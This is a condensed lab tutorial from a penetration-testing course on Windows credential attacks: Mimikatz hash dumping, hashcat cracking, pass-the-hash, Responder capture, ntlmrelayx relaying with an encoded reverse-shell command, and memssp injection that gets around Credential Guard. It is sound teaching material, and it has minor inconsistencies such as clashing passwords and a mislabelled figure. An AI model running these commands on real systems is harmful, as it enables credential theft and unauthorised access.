# 16.3. Working with password hashes (PEN-200 Module 16, source capture from OffSec portal)

Source page: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/password-attacks-45022
Sub-section URLs:
- 16.3.1 Cracking NTLM: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/working-with-password-hashes-45019/cracking-ntlm-44965
- 16.3.2 Passing NTLM: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/working-with-password-hashes-45019/passing-ntlm-44966
- 16.3.3 Cracking Net-NTLMv2: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/working-with-password-hashes-45019/cracking-net-ntlmv2-44970
- 16.3.4 Relaying Net-NTLMv2: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/working-with-password-hashes-45019/relaying-net-ntlmv2-44969
- 16.3.5 Windows Credential Guard: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/working-with-password-hashes-45019/windows-credential-guard-187949

== 16.3 intro ==
Learning Objectives: Obtain and crack Net-NTLMv2 password hashes; Pass NTLM hashes; Obtain and crack Net-NTLMv2 hashes; Relay Net-NTLMv2 hashes; Windows Credential Guard.
We gain privileged access and extract password hashes from the OS; we can also create/intercept Windows network authentication requests and reuse them (pass-the-hash, relay). Two Windows hash implementations covered: NTLM (NTHash) and Net-NTLMv2.

== 16.3.1 Cracking NTLM ==
- Windows stores hashed passwords in the SAM database (C:\Windows\system32\config\sam), used to authenticate local/remote users.
- SYSKEY (Win NT4 SP3) partially encrypts the SAM. Two hash formats: LM (DES-based, very weak: case-insensitive, max 14 chars, split into two 7-char halves hashed separately; disabled by default since Vista/Server 2008) and NTLM.
- NTLM: case-sensitive, not split, but NOT salted. Salts = random bits appended before hashing, defeat precomputed (Rainbow Table) attacks.
- "NTLM hash" = formally NTHash (term used for clarity).
- Can't copy/move SAM while Windows runs (kernel exclusive lock). Use Mimikatz: extracts plaintext passwords and hashes; sekurlsa module reads from LSASS process memory (handles auth, password changes, access tokens). LSASS runs as SYSTEM.
- Need to run Mimikatz as Administrator+ with SeDebugPrivilege enabled (debug other users' processes). Can elevate to SYSTEM with PsExec or Mimikatz token::elevate (needs SeImpersonatePrivilege, which all local admins have by default).
- Target: MARKETINGWK01 192.168.50.210, RDP as offsec / password lab.

Get-LocalUser to list local users (shows nelly, offsec, etc.) [Listing 37]
Goal: obtain nelly's plaintext by cracking the NTLM hash.
Mimikatz at C:\tools\mimikatz.exe. Start PowerShell as Administrator (Figure 8), confirm UAC.
cd C:\tools ; .\mimikatz.exe [Listing 38]. Commands are module::command (e.g. privilege::debug).
sekurlsa::logonpasswords = extract all; lsadump::sam = extract NTLM hashes from SAM (needs token::elevate first). Enable SeDebugPrivilege with privilege::debug.
mimikatz: privilege::debug ; token::elevate ; lsadump::sam -> reveals NTLM hashes: offsec 2892d26cdf84d7a70e2eb3b9f05c425e, nelly 3ae8e5f0ffabb3a627672e1600f1ba10 [Listing 39]
Copy nelly's hash into nelly.hash on Kali [Listing 40: 3ae8e5f0ffabb3a627672e1600f1ba10].
hashcat --help | grep -i "ntlm" -> NTLM = mode 1000 [Listing 41].
hashcat -m 1000 nelly.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force -> cracked: nicole1 [Listing 42]. Confirm via RDP (Figure 9).
Takeaway: Mimikatz to obtain NTLM hashes, then cracking methodology; works in enterprise AD environments too.
16.3.1 exercise prompts: none shown.

== 16.3.2 Passing NTLM ==
Pass-the-hash (PtH): authenticate to local/remote target with username + NTLM hash instead of plaintext. Works because NTLM/LM hashes aren't salted and are static between sessions. A hash found on one target can authenticate to another if same username+password; for code execution the account also needs admin privileges on the second target.
If not the local Administrator user, target needs specific config: since Vista, UAC remote restrictions are on by default, preventing admin-rights commands on remote systems for local-admin-group users aside from the built-in local Administrator.
Scenario: already on FILES01, have gunther / password123!. Want Administrator's NTLM hash to reach FILES02; goal: access restricted SMB share and get interactive shell on FILES02. Assume local Administrator password is the same on FILES01 and FILES02 (common).
RDP FILES01 192.168.50.211 as gunther/password123!. In Explorer open \\192.168.50.212\secrets -> prompted for creds; gunther creds fail (Windows cannot access share) -> account absent on FILES02 or lacks permission (Figure 10).
Get Administrator NTLM hash with Mimikatz on FILES01 (C:\tools): privilege::debug ; token::elevate ; lsadump::sam -> Administrator RID 500 hash 7a38310ea6f0027ee955abed1762964b [Listing 43].
PtH tools: smbclient, CrackMapExec (SMB enum/mgmt); impacket psexec.py, wmiexec.py (command execution); also RDP, WinRM, Mimikatz.
smbclient to access share with hash: escape backslashes, -U Administrator, --pw-nt-hash:
smbclient \\\\192.168.50.212\\secrets -U Administrator --pw-nt-hash 7a38310ea6f0027ee955abed1762964b ; dir ; get secrets.txt [Listing 44]. Found secrets.txt.
Interactive shell via impacket psexec.py (like Sysinternals PsExec: finds writable share, uploads exe, registers service, starts it). Use impacket-scripts package.
impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@192.168.50.212 [Listing 45]. LMHash = 32 zeros. Target format username@IP. Empty final arg -> cmd.exe interactive shell. Result: shell as nt authority\system (psexec always gives SYSTEM), hostname FILES02.
wmiexec.py gives shell as the authenticating user instead of SYSTEM:
impacket-wmiexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@192.168.50.212 [Listing 46] -> whoami files02\administrator.
16.3.2 exercise prompts: none shown.

== 16.3.3 Cracking Net-NTLMv2 ==
When we have a shell as an unprivileged user (can't run Mimikatz), abuse the Net-NTLMv2 network authentication protocol (formally NTLMv2). Manages auth for Windows clients/servers over a network.
High level: client sends request for SMB share access; server sends a challenge; client encrypts data with NTLM hash as response to prove identity; server grants/denies. Net-NTLMv2 still common (legacy devices; less secure than Kerberos).
Need target to start Net-NTLMv2 auth against a system we control; prepare our system to handle auth and reveal the Net-NTLMv2 hash used.
Responder tool: built-in SMB server, prints captured Net-NTLMv2 hashes. Also HTTP/FTP servers and LLMNR/NBT-NS/MDNS poisoning (MITRE T1557). Focus here: SMB server to capture hashes.
Force auth: with code execution, run ls \\192.168.119.2\share in PowerShell (Responder listening on that IP). Without code exec: e.g. web upload form on a Windows server, enter a UNC path \\192.168.119.2\share\nonexistent.txt; if the app uploads via SMB, the server authenticates to our SMB server.
Setup: Responder on Kali as SMB server; target FILES01 192.168.50.211; assume a bind shell on target port 4444.
nc 192.168.50.211 4444 ; whoami -> files01\paul ; net user paul (member of Remote Desktop Users and Users, not local admin) [Listing 47].
paul is in Remote Desktop Users (can RDP). Assume gunther unavailable; only paul here. No privileges for Mimikatz, so use Responder.
ip a (find interfaces, e.g. tap0 = 192.168.119.2) ; sudo responder -I tap0 (pre-installed; needs root for raw sockets). SMB server [ON] [Listing 48].
In paul's bind shell: dir \\192.168.119.2\test ("test" arbitrary) -> Access is denied [Listing 49].
Responder tab shows captured [SMB] NTLMv2-SSP Username FILES01\paul and the Net-NTLMv2 Hash: paul::FILES01:1f9d4c51f6e74653:795F138EC69C274D0FD53BB32908A72B:0101... [Listing 50].
Save to paul.hash. hashcat -hh | grep -i "ntlm" -> NetNTLMv2 = mode 5600 [Listing 51].
hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force -> cracked: 123Password123 [Listing 51 (reused)]. Confirm via RDP (Figure 11).
16.3.3 exercise prompts: none shown. (Listing 51 number used twice in source.)

== 16.3.4 Relaying Net-NTLMv2 ==
Access to FILES01 as unprivileged user files02admin (can't run Mimikatz). Captured Net-NTLMv2 hash but can't crack it (too complex). Username suggests the user may be local admin on FILES02 -> relay attack.
Use dir in the bind shell to create an SMB connection to Kali, but forward (relay) the auth to FILES02. If files02admin is a local user on FILES02, auth is accepted; if that user has local admin privileges, we can execute commands over SMB (like psexec/wmiexec).
Not using local Administrator here -> target must have UAC remote restrictions DISABLED or command exec fails. If enabled, only the local Administrator user works for relay.
Tool: ntlmrelayx (impacket). Sets up SMB server and relays incoming SMB auth to a chosen target.
impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.50.212 -c "powershell -enc JABjAGwAaQBlAG4AdA..." [Listing 52]. --no-http-server (relaying SMB), -smb2support, -t target FILES02, -c command (base64 PowerShell reverse shell to Kali port 8080).
nc -nvlp 8080 (catch reverse shell) [Listing 53].
nc 192.168.50.211 5555 (bind shell on FILES01) ; whoami -> files01\files02admin ; dir \\192.168.119.2\test [Listing 54].
ntlmrelayx: Received connection from 192.168.50.211, attacking smb://192.168.50.212; Authenticating as FILES01/FILES02ADMIN SUCCEED; Executed specified command [Listing 55].
Netcat listener catches reverse shell: whoami -> nt authority\system, hostname FILES02 [Listing 56].
Takeaway: start an SMB connection to crack OR relay the Net-NTLMv2 hash; UAC remote restrictions limit which users work outside AD.
16.3.4 exercise prompts: none shown.

== 16.3.5 Windows Credential Guard ==
Beyond local accounts: domain accounts. Domain credential info (domain hashes) is stored in lsass.exe memory, not the SAM. Mimikatz can locate it (run as Admin+ with SeDebugPrivilege). If obtained, crack it or pass-the-hash.
Mimikatz at C:\tools\mimikatz\mimikatz.exe. RDP into CLIENTWK246 as CORP\Administrator / QWERTY!@#:
xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:192.168.50.246 /dynamic-resolution [Listing 57]
After login, LSASS caches the domain user's info. To dump, RDP into CLIENTWK246 as offsec (local admin) / lab. Start Windows Terminal as Administrator, cd C:\tools\mimikatz\, run mimikatz.exe.
privilege::debug ; sekurlsa::logonpasswords [Listing 58] -> local offsec NTLM 2892d26cdf84d7a70e2eb3b9f05c425e; and CORP\Administrator NTLM 160c0b16dd0ee77e7c494e38252f7ddf.
Pass-the-hash to SERVERWK248 192.168.50.248:
impacket-wmiexec -debug -hashes 00000000000000000000000000000000:160c0b16dd0ee77e7c494e38252f7ddf CORP/Administrator@192.168.50.248 [Listing 59].
Mitigation = Virtualization-based Security (VBS): uses CPU hardware virtualization to create/isolate secure memory regions (root of trust). Runs a hypervisor on the hardware (via Hyper-V). Virtual Secure Mode (VSM) = hypervisor capabilities for Hyper-V partitions.
VSM isolates sensitive info in memory, reachable only via the hypervisor (higher priv than kernel; even SYSTEM can't access). Isolation via Virtual Trust Levels (VTLs): up to 16, VTL0 least privileged. Windows uses two:
- VTL0 (VSM Normal Mode): regular user-mode processes + normal kernel (nt) + kernel-mode data.
- VTL1 (VSM Secure Mode): isolated Windows env for critical functions. User-mode in VTL1 = Isolated User-Mode (IUM); its processes = Trusted Processes / Secure Processes / Trustlets.
VSM is the base for Device Guard, virtual TPMs, and Credential Guard. Premiered Win10 / Server 2016, not on by default then (so most enterprise machines lack it); now default on modern installs. Updated (not fresh-installed) machines keep prior state (if previously disabled, stays disabled).
Credential Guard: when enabled, LSASS runs as a trustlet in VTL1 named LSAISO.exe (LSA Isolated), communicating with LSASS.exe in VTL0 over an RPC channel. Cached hashes/credentials then live in VTL1, so Mimikatz can't read them.
Demo on CLIENTWK245 (Credential Guard enabled). RDP as CORP\Administrator / QWERTY!@#:
xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:192.168.50.245 /dynamic-resolution [Listing 60]
Reconnect as offsec (local admin) / lab. Start Windows Terminal as Administrator.
Confirm Credential Guard: Get-ComputerInfo -> DeviceGuardSecurityServicesRunning: {CredentialGuard, HypervisorEnforcedCodeIntegrity} [Listing 61].
cd C:\tools\mimikatz\ ; .\mimikatz.exe ; privilege::debug ; sekurlsa::logonpasswords [Listing 62] -> for CORP\Administrator, shows "LSA Isolated Data: NtlmHash" with Encrypted blob instead of the NTLM hash -> can't obtain the cached hash.
Note: Credential Guard only protects non-local users; local users' NTLM hashes are still obtainable.
Bypass: intercept credentials at login instead of reading cache. Windows auth mechanisms: LSA Authentication, Winlogon, SSPI, etc. SSPI is foundational (all apps/services needing auth route to it). Windows ships several Security Support Providers (SSPs: Kerberos SSP, NTLM SSP, ...) as DLLs; SSPI picks which to use.
We can register multiple SSPs via the AddSecurityPackage API, or via registry HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Lsa\Security Packages. At startup lsass.exe loads the SSP DLLs listed there. A custom SSP registered with LSASS could force SSPI to use our malicious SSP DLL.
Mimikatz memssp: provides SSP functionality and injects directly into lsass.exe memory without dropping a DLL on disk. An SSP is called with plaintext credentials via SSPI, so we intercept them directly (no hash needed).
On CLIENTWK245: privilege::debug ; misc::memssp -> "Injected =)" [Listing 63].
Wait for another user to connect (or social-engineer one). Close RDP, reconnect as CORP\Administrator / QWERTY!@#:
xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:192.168.50.245 /dynamic-resolution [Listing 64]
Injected SSP logs creds to C:\Windows\System32\mimilsa.log. Reconnect as offsec (local admin) / lab, Windows Terminal as Administrator.
type C:\Windows\System32\mimilsa.log [Listing 65] -> captured plaintext: CORP\Administrator QWERTY123!@# ; CLIENTWK245\offsec lab ; machine account entries.
Takeaway: dumped cached credentials with Credential Guard disabled; with it enabled the cache is protected; circumvented by injecting an SSP (memssp) to capture plaintext at login.
16.3.5 exercise prompts (unanswered):
1. What domain does the Administrator user extracted from Mimikatz belong to?
2. What is the name of the hypervisor developed by Microsoft?
3. In which Virtual Trust Level (VTL) can LSAISO.exe be found?
4. In what format must Security Support Providers be in to register in lsass.exe?

Figures: Figure 8 "Start PowerShell as Administrator"; Figure 9 "RDP Connection as nelly"; Figure 10 "RDP Connection as nelly"; Figure 11 "RDP Connection as paul". No figures in 16.3.4 or 16.3.5.
